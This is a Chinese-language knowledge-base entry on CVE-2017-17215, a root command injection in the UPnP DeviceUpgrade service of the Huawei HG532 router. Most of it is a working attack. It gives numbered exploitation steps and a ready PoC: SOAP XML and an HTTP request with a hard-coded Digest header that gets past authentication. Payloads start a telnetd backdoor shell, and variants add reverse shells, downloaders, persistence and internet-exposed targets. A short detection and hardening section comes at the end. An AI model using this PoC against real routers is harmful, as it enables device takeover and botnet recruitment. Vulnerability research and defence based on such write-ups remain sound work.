---
id: iot-protocol-huawei-hg532-upnp-deviceupgrade-command-injection
title: 华为 HG532 UPnP DeviceUpgrade SOAP 命令注入
type: scenario
domain: iot
path: iot/protocol
technique: upnp-soap-command-injection
tags:
- iot
- upnp
- soap
- command-injection
- huawei
- router
- firmware
- cve-2017-17215
cve:
- CVE-2017-17215
severity: critical
confidence: high
status: verified
created: '2026-11-04'
updated: '2026-11-20'
verification:
  verified_by: verifier-B
  verified_at: '2026-11-04T18:45:57+08:00'
  notes: 已对照原文与 28 张截图核对：dispatcher 查表链、snprintf/system 代码、Digest 默认凭据、SOAPAction/URN、telnetd 注入与 54 秒超时均一致；原文仅给设备型号和固件包名，未给受影响版本区间（未验证点：未独立复现）。2026-11-20 依另一篇 CVE-2017-17215 复现文章（QEMU 仿真 HG532e，实测 mkdir 成功）核对修正：该 PoC 未发送 SOAPAction、XML 命名空间用 urn:schemas-upnp-org:service:WANPPPConnection:1 仍可打通，且直接使用 CheckPoint 公布的固定 nonce/response Digest 头通过认证，说明 SOAPAction/URN 并非必需、该固件未真正校验 digest response；触发条件与 PoC 已相应修正。
url: /docs/iot/protocol/iot-protocol-huawei-hg532-upnp-deviceupgrade-command-injection/
draft: false
kb_aliases:
- CVE-2017-17215
- HG532 RCE
- DeviceUpgrade_1 命令注入
- 华为路由器 UPnP 注入
---

## 一句话结论

华为 HG532 的 `upnp` 进程在处理 `/ctrlt/DeviceUpgrade_1` SOAP 请求时，把 `NewDownloadURL` 与 `NewStatusURL` 原样拼进 `upg ...` 命令并交给 `system()`，攻击者用 `;命令;` 即可在路由器上以 root 权限执行任意命令。

## 原理

- UPnP 请求进入 dispatcher 后，通过 action 名查表：`UPnPGetActionByName` 在 `g_astActionArray` 中找到 `Upgrade`，返回处理函数地址，再由 `move $t9, $s1; jalr $t9` 间接调用。动作由 URL 路径 `/ctrlt/DeviceUpgrade_1` 决定，XML 的命名空间 URN 与 `SOAPAction` 头都不参与选择，可任意填写或省略。
- 处理函数用 `ATP_XML_GetChildNodeByName` 从 SOAP XML 中取出 `NewDownloadURL`、`NewStatusURL` 两个子节点的文本，只检查非空，不检查内容。
- 随后执行 `snprintf(buf, 0x400, "upg -g -U %s -t '1 Firmware Upgrade Image' -c upnp -r %s -d -b", NewDownloadURL, NewStatusURL)`，再 `system(buf)`。
- `system()` 调用 `/bin/sh -c`，`;`、`$(...)`、反引号都会重新获得命令分隔/替换语义。两个 `%s` 都来自攻击者，故形成命令注入。
- `upnp` 以 root 运行，注入命令继承 root 权限。认证层是 HTTP Digest，但设备保留出厂默认凭据，等于可绕过。

## 触发条件

- 目标暴露 TCP 37215（HG532 UPnP 服务），LAN 侧默认可达；公网暴露的设备同样可打。
- 请求路径必须是 `/ctrlt/DeviceUpgrade_1`，dispatcher 按路径选动作；XML 的命名空间 URN 不参与校验（复现 PoC 用 `urn:schemas-upnp-org:service:WANPPPConnection:1` 同样成功），也不要求 `SOAPAction` 头。
- 认证为 HTTP Digest（realm `HuaweiHomeGateway`，出厂默认凭据 `dslf-config:admin`）；但公开复现与 Mirai 野利用都直接发送固定的预计算 Authorization 头（nonce/response 写死）即可通过，说明该固件并未真正校验 digest response。
- 请求体必须同时包含非空的 `NewDownloadURL` 与 `NewStatusURL`，两个字段都可注入。

## 利用步骤

1. 向 `/ctrlt/DeviceUpgrade_1` 发一个未认证 POST，读取 `401` 响应里的 `nonce`（仅当需要实算 Digest 时）。
2. 优先直接带公开利用中的固定 Authorization 头（CheckPoint 公布的 `nonce=88645cef...`、`response=3612f843...`，见 PoC）——实测与 Mirai 野利用均不做实算即可通过。若目标固件确实校验，再用默认凭据实算 Digest：`HA1=MD5(user:realm:pass)`，`HA2=MD5(POST:/ctrlt/DeviceUpgrade_1)`，`response=MD5(HA1:nonce:nc:cnonce:auth:HA2)`。
3. 带 `Authorization: Digest ...` 重发，`NewStatusURL` 填 `;telnetd -p 9999;`（或 `;echo PWNED > /tmp/pwned;`）。
4. `system()` 会阻塞等待 telnetd，HTTP 可能超时，这是正常现象。
5. 约 1 分钟内连接 9999 端口；telnetd 的约 54 秒超时退出前可拿到 shell。设备若把 `/bin/cli` 换成 `/bin/sh`，连接后直接是 root shell。

## PoC

```xml
<?xml version="1.0" ?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"
            s:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
  <s:Body>
    <u:Upgrade xmlns:u="urn:schemas-upnp-org:service:WANPPPConnection:1">
      <NewStatusURL>;echo PWNED > /tmp/pwned;</NewStatusURL>
      <NewDownloadURL>HUAWEIUPNP</NewDownloadURL>
    </u:Upgrade>
  </s:Body>
</s:Envelope>
```

`u:` 前缀与命名空间 URN 任意：服务端按 URL 路径 `/ctrlt/DeviceUpgrade_1` 选动作，再用 `ATP_XML_GetChildNodeByName` 按标签名取子节点，公开复现用的就是上面的 `urn:schemas-upnp-org:service:WANPPPConnection:1`。

```http
POST /ctrlt/DeviceUpgrade_1 HTTP/1.0
Host: target:37215
Content-Type: text/xml
# SOAPAction 头非必需，公开 PoC 不发送
Authorization: Digest username="dslf-config", realm="HuaweiHomeGateway", nonce="88645cefb1f9ede0e336e3569d75ee30", uri="/ctrlt/DeviceUpgrade_1", qop=auth, nc=00000001, cnonce="248d1a2560100669", response="3612f843a42db38f48f59d2a3597e19c", algorithm=MD5
Content-Length: <len>

<上面的 SOAP XML>
```

注意：精简 busybox 可能没有 `touch`/`id`/`uname`，验证时优先用 `echo`、`ls`、`cat` 等内置命令。

## 变体与关联

- 变体：`$(cmd)`、反引号、`&&`、`||` 均可作为注入分隔；命令可换成反弹 shell、下载器或持久化脚本。
- 变体：两个 XML 字段都可注入——原文实测 `NewStatusURL=;mkdir hell;` 与 `NewDownloadURL=;mkdir hello;` 同时生效，`NewStatusURL` 被过滤时可换 `NewDownloadURL`。
- 变体：Digest 头固定写死即可通过（见触发条件）；设备无 `nc`/`python` 等反弹工具时，需交叉编译静态客户端上传或改用写文件/改配置持久化。
- 变体：把 `telnetd -p` 换成设备上可用的任意监听/后门程序；也可直接写文件改配置。
- 关联：Satori/OKIRU 等 Mirai 变种曾大规模利用该漏洞；同类 UPnP SOAP 服务常把 XML 字段拼进 `system()`。
- 关联：[[code-analysis-reverse-firmware-huawei-squashfs-mips-emulation]] 提供该固件的解包与仿真方法。

## 检测与防御

- 检测：对 37215 端口的扫描与 POST `/ctrlt/DeviceUpgrade_1`（公开利用未必带 `SOAPAction`，不要以该头为唯一判据）；XML 字段中出现 `;`、`$(`、反引号、`telnetd`、`/bin/sh`。
- 检测：设备侧异常子进程、9999 等非预期监听端口、向外的反弹连接；`upnp` 进程长时间阻塞在 `system()`。
- 修复：升级到厂商修复版本，或淘汰停产设备；无法升级时在边界封禁 37215 与 UPnP 相关端口。
- 加固：修改出厂默认凭据，关闭 WAN 侧 UPnP，把设备管理面限制在可信网段；运营商侧对 CPE 做准入与版本核查。
- 注意：仅改密码不能修复命令注入，只是提高利用门槛；根因是未过滤拼接 `system()`。
